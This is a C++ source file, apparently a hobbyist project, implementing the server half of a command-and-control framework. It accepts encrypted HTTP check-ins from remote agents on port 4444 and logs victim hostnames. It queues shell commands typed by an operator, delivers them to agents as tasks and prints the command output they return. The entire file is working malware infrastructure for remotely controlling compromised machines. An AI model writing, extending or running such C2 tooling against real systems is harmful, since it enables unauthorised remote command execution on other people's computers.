//this is the server side of the c2 engine crazy right
//listens for the agents check-ins, prints the hostname, sends noop back

#ifdef _WIN32
    #include <winsock2.h>
    #include <ws2tcpip.h>
#else
    #include <sys/socket.h>
    #include <arpa/inet.h>
    #include <unistd.h>
    #include <sys/select.h>
#endif

#include <cstdio>
#include <cstring>
#include "net.h"
#include "http.h"


static const uint16_t LISTEN_PORT = 4444;


//--Pending_task--------------------------------------------
//Holds the next command to send to the agent
//Empty string = nothing queued = send NOOP
//Max of 512 bytes - enough for any shell command

static char pending_task[512] = {0};
static bool task_sent         = false;

//platform_int()---------------------------------------------
bool platform_init(){
#ifdef _WIN32
    WSAData wsa;
    if (WSAStartup(MAKEWORD(2,2), &wsa) != 0)
    {
        printf("[!] WSAStartup failed\n");
        return false;
    }
#endif
    return true;
}

void platform_close_socket(socket_t sock){
    #ifdef _WIN32
        closesocket(sock);
    #else
        close(sock);
    #endif
}

//handle_client------------------------------------------------
//called once per agent connection
//Reads one frame, Handles it, sends a response, closes the connection

void handle_client(socket_t client, const char* client_ip) {
    printf("[+] HTTP connection from %s\n", client_ip);

    // ── Read HTTP request — body contains our TLV frame ───────────────────────
    uint8_t* http_body = nullptr;
    uint32_t http_body_len = 0;

    if (!http_recv_request(client, http_body, http_body_len)) {
        printf("[!] http_recv_request failed\n");
        platform_close_socket(client);
        return;
    }

    // Parse TLV frame from HTTP body
    if (http_body_len < 5) {
        printf("[!] HTTP body too short\n");
        delete[] http_body;
        platform_close_socket(client);
        return;
    }

    MsgType  msg_type = (MsgType)http_body[0];
    uint32_t payload_len;
    memcpy(&payload_len, http_body + 1, 4);
    payload_len = ntohl(payload_len);

    uint8_t* payload = nullptr;
    uint32_t plain_len = 0;

    if (payload_len > 0 && payload_len <= http_body_len - 5) {
        // Decrypt payload
        uint8_t* plain = new uint8_t[payload_len];
        int dec_len = aes_decrypt(http_body + 5, (int)payload_len, plain);
        if (dec_len < 0) {
            printf("[!] AES decrypt failed\n");
            delete[] plain;
            delete[] http_body;
            platform_close_socket(client);
            return;
        }
        payload   = plain;
        plain_len = (uint32_t)dec_len;
    }
    delete[] http_body;

    // ── Dispatch ──────────────────────────────────────────────────────────────
    switch (msg_type) {

    case MsgType::CHECKIN: {
        printf("[+] CHECKIN from %s — hostname: %.*s\n",
               client_ip, (int)plain_len, (char*)payload);
        delete[] payload;
        payload = nullptr;

        if (pending_task[0] != '\0' && !task_sent) {
            // Encrypt and send TASK
            task_sent = true;
            uint32_t task_len = (uint32_t)strlen(pending_task);
            uint8_t* enc_task = new uint8_t[task_len + 32];
            int enc_task_len  = aes_encrypt((uint8_t*)pending_task,
                                             (int)task_len, enc_task);
            if (enc_task_len < 0) {
                printf("[!] AES encrypt failed\n");
                delete[] enc_task;
                platform_close_socket(client);
                return;
            }

            // Build TLV frame
            uint32_t frame_len = 5 + (uint32_t)enc_task_len;
            uint8_t* frame     = new uint8_t[frame_len];
            frame[0] = (uint8_t)MsgType::TASK;
            uint32_t net_len = htonl((uint32_t)enc_task_len);
            memcpy(frame + 1, &net_len, 4);
            memcpy(frame + 5, enc_task, enc_task_len);
            delete[] enc_task;

            // Send as HTTP response
            if (!http_send_response(client, frame, frame_len)) {
                printf("[!] Failed to send TASK\n");
            } else {
                printf("[*] TASK sent: %s\n", pending_task);
            }
            delete[] frame;

            // Now read the RESULT — agent sends a second HTTP POST
            // Close this connection first — agent will reconnect for RESULT
            // (handled by agent sending RESULT as separate beacon)

        } else {
            // Send NOOP
            uint8_t noop_frame[5];
            noop_frame[0] = (uint8_t)MsgType::NOOP;
            uint32_t zero = 0;
            memcpy(noop_frame + 1, &zero, 4);

            if (!http_send_response(client, noop_frame, 5)) {
                printf("[!] Failed to send NOOP\n");
            } else {
                printf("[+] NOOP sent\n");
            }
        }
        break;
    }

    case MsgType::RESULT: {
        printf("[*] RESULT from %s:\n%.*s\n",
               client_ip, (int)plain_len, (char*)payload);
        delete[] payload;

        // Send empty 200 OK to acknowledge
        uint8_t ack[5];
        ack[0] = (uint8_t)MsgType::NOOP;
        uint32_t zero = 0;
        memcpy(ack + 1, &zero, 4);
        http_send_response(client, ack, 5);

        memset(pending_task, 0, sizeof(pending_task));
        task_sent = false;
        break;
    }

    default:
        printf("[!] Unknown message type: 0x%02x\n", (uint8_t)msg_type);
        delete[] payload;
        break;
    }

    platform_close_socket(client);
}

//sorry for all this demarcations it's good for code readability
//main-----------------------------------------------
int main(){
    if (!platform_init()) return 1; //doing this does absolutely nothing you can write the if/else statement in another way if you feel like

    //create a listening socket
    socket_t listener = socket(AF_INET, SOCK_STREAM, 0);
    if (listener == INVALID_SOCK)
    {
        printf("[!] socket() failed\n");
        return 1;
    }
    
    //SO_REUSEADDR - if the server crashes and restarts, the port is still in TIME_WAIT state and bind() would fail without option
    //This tells the OS: "let us reuse the port immediately"

    int opt = 1;
    setsockopt(listener, SOL_SOCKET, SO_REUSEADDR, (const char*)&opt, sizeof(opt));

    //bind - attach the socket to a local port
    struct sockaddr_in addr;
    memset(&addr,0, sizeof(addr));
    addr.sin_family = AF_INET;
    addr.sin_port = htons(LISTEN_PORT);
    addr.sin_addr.s_addr = INADDR_ANY; //Accept connection on the interface

    if (bind(listener, (struct sockaddr*)&addr, sizeof(addr)) != 0)
    {
        printf("[!] bind() failed - is port %d already in use?\n", LISTEN_PORT);
        platform_close_socket(listener);
        return 1;
    }
    
    //listen - mark the socket as passive (accepting connections)
    //The '5' is the backlog - how many pending connections the OS queues
    //before refusing new ones. 5 is fine for a single agent test

    if (listen(listener, 5) != 0)
    {
        printf("[!] listen() failed\n");
        platform_close_socket(listener);
        return 1;
    }
    
    printf("[*] Server listening on port %d\n", LISTEN_PORT);

    //Accept loop - runs forever, handles one Agent at a time
    //main select loop

    while (true)
    {
       //rebuild the fd_set every iteration - select() modifies it in place
       fd_set readfds;
       FD_ZERO(&readfds); // 
       FD_SET(listener, &readfds); //watch for agent connections

    #ifndef _WIN32
        FD_SET(STDIN_FILENO, &readfds); //watch for operator output
        //STDIN_FILENO = 0 (the keyboard)
        //wow so windows being windows does not allow select() to work reliably 
        
        int nfds = listener + 1; //select() needs highest fd + 1;
    #endif
        //Timeout:wake up every 5 seconds even if nothing happens
        //without timeout, select() blocks forever if no agent connects

        struct timeval tv;
        tv.tv_sec = 5;
        tv.tv_usec = 0;
    
    #ifdef _WIN32
        int ready = select((int)listener + 1, &readfds, nullptr, nullptr, &tv);
    #else 
        int ready = select(nfds, &readfds, nullptr, nullptr, &tv);
    #endif
        
        if(ready < 0){
            printf("[!] select() error\n");
            break;
        }

        if(ready == 0){
            //Timeout -- Nothing happened, loop again
            //Good place to print the heartbeat
            printf("[!] Heartbeat timed out..... Waiting..");
            continue;
        }

    //---------check if the operator typed a command---------------------------------------
    #ifndef _WIN32
        if (FD_ISSET(STDIN_FILENO, &readfds))
        {
            //fgets reads one line from stdin including newline
            char input[512] = {0};
            if (fgets(input , sizeof(input), stdin))
            {
                //Strip the trailing newline fgets leaves in
                //strcspn returns the index of the first \n or \r

                // Strip ALL trailing whitespace — newlines, carriage returns, spaces
            size_t end = strlen(input);
            while (end > 0 && (input[end-1] == '\n' || input[end-1] == '\r' || input[end-1] == ' ')) {
            input[--end] = '\0';
            }    
            }
            if (input[0] != '\0') 
                {
                    strncpy(pending_task,input, sizeof(pending_task) - 1);
                    printf("[*] Task queued: \"%s\"\n", pending_task);
                    printf("[*] Waiting for agent to check in.....\n");
                }
                
            
        }
    #endif
        //--Check if an agent is connecting----------------------
        if(FD_ISSET(listener, &readfds)){
            struct sockaddr_in client_addr;
            socklen_t client_len = sizeof(client_addr);

            socket_t client = accept(listener, (struct sockaddr*)&client_addr, &client_len);
            if (client == INVALID_SOCK)
            {
                printf("[!] accept() failed\n");
                continue;
            }
            char client_ip[INET_ADDRSTRLEN];
            inet_ntop(AF_INET, &client_addr.sin_addr, client_ip, sizeof(client_ip));

            handle_client(client, client_ip);

        }
        
    }
    platform_close_socket(listener);
    return 0;
}
